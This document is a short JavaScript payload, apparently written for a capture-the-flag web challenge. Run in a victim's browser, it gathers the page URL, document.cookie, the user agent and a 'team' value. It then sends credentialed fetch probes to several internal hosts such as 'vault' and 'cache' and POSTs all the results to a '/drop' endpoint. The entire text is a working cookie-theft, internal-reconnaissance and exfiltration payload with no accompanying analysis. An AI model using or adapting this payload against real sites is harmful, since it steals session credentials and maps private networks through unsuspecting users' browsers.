(async()=>{
  const out={href:location.href,origin:location.origin,cookie:document.cookie,team:(document.getElementById('team')||{}).value,ua:navigator.userAgent,probe:{}};
  const hosts=['http://vault:3000','http://vault.wrapped.local:3001','http://vault:3001','http://vault.wrapped.local:3000','http://vault','http://cache:8080'];
  for(const h of hosts){
    try{const t0=Date.now();const r=await fetch(h+'/',{mode:'no-cors',credentials:'include'});
      out.probe[h]='ok '+(Date.now()-t0);}
    catch(e){out.probe[h]='ERR '+e.name;}
    try{const r2=await fetch(h+'/',{mode:'cors',credentials:'include'});
      out.probe[h+'#cors']='cors '+r2.status;}
    catch(e){out.probe[h+'#cors']='corsERR '+e.name;}
  }
  try{await fetch('/drop?t='+encodeURIComponent(out.team),{method:'POST',body:JSON.stringify(out)});}catch(e){}
})()
